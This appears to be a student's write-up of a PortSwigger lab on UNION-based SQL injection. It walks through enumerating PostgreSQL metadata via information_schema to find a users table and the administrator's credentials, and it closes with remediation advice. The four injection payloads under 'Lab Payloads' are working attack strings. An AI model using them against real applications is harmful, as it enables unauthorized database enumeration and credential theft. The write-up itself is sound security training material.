# Lab 05 — SQL Injection: Listing Database Contents on Non-Oracle Databases

| Field | Details |
|---|---|
| Vulnerability | SQL injection |
| Difficulty | Practitioner |
| Objective | Identify the relevant user table and retrieve the lab administrator's credentials |
| Injection point | The <code>category</code> query parameter |
| Database syntax in this write-up | PostgreSQL-style metadata and concatenation |

## Overview

This lab demonstrates how a UNION-based SQL injection can query database metadata. Non-Oracle database engines commonly expose metadata through the <code>information_schema</code> views.

The exact schema names and case handling vary by database. This write-up uses the PostgreSQL-style <code>public</code> schema shown in the lab workflow.

## Tools

- Browser with FoxyProxy
- Burp Suite Community Edition
- Repeater

## Procedure

1. Open the lab, select a category, and capture the request.
2. Send the request to Repeater and locate the <code>category</code> parameter.
3. Determine the original query's column count. This lab uses two columns.
4. Confirm that a two-column UNION query is accepted.
5. Test compatible text values to identify the output columns that can display strings.
6. Query <code>information_schema.tables</code> to identify the lab's user table in the <code>public</code> schema.
7. Query <code>information_schema.columns</code> to identify the username and password columns.
8. Use the discovered identifiers in the lab's intended UNION query.
9. Locate the administrator record and use the lab credentials to complete the assigned login objective.
10. Confirm completion using the Academy's **Lab Solved** banner.

## Lab Payloads

Confirm the output shape:

~~~sql
'+UNION+SELECT+NULL,NULL--+
~~~

Check text compatibility:

~~~sql
'+UNION+SELECT+'a','a'--+
~~~

List tables in the PostgreSQL <code>public</code> schema:

~~~sql
'+UNION+SELECT+'a',table_name
FROM+information_schema.tables
WHERE+table_schema='public'--+
~~~

List columns in the lab's discovered user table:

~~~sql
'+UNION+SELECT+'a',column_name
FROM+information_schema.columns
WHERE+table_name='users_xxxx'--+
~~~

The final lab query uses the table and column identifiers actually returned by the lab. Replace the illustrative <code>users_xxxx</code> and column names with the values from your own lab instance.

## Why It Works

The <code>information_schema</code> views describe database objects visible to the current database user. A UNION query can display selected metadata when its column count and data types match the original result.

In PostgreSQL, <code>table_schema='public'</code> restricts the table lookup to that schema. Other engines may require a different schema or current-database filter.

## Security Impact

If application input can alter SQL structure, an attacker may be able to enumerate database objects and expose records accessible to the application's database account. The impact depends on the account's permissions and the data returned by the application.

## Root Cause and Remediation

Use parameterized queries for all user-controlled values. Apply least privilege to the database account, restrict access to unnecessary metadata, and do not rely on hiding table names as a security control.

## Evidence

<img width="1917" height="906" alt="PortSwigger lab completion screenshot" src="https://github.com/user-attachments/assets/6fd2b61f-0f4b-45b7-866e-a434faf1025a" />

## Key Takeaways

- Metadata views can reveal table and column names.
- Schema filters are database-specific.
- Database permissions determine which metadata and records an application account can access.

## Reference

[PortSwigger SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
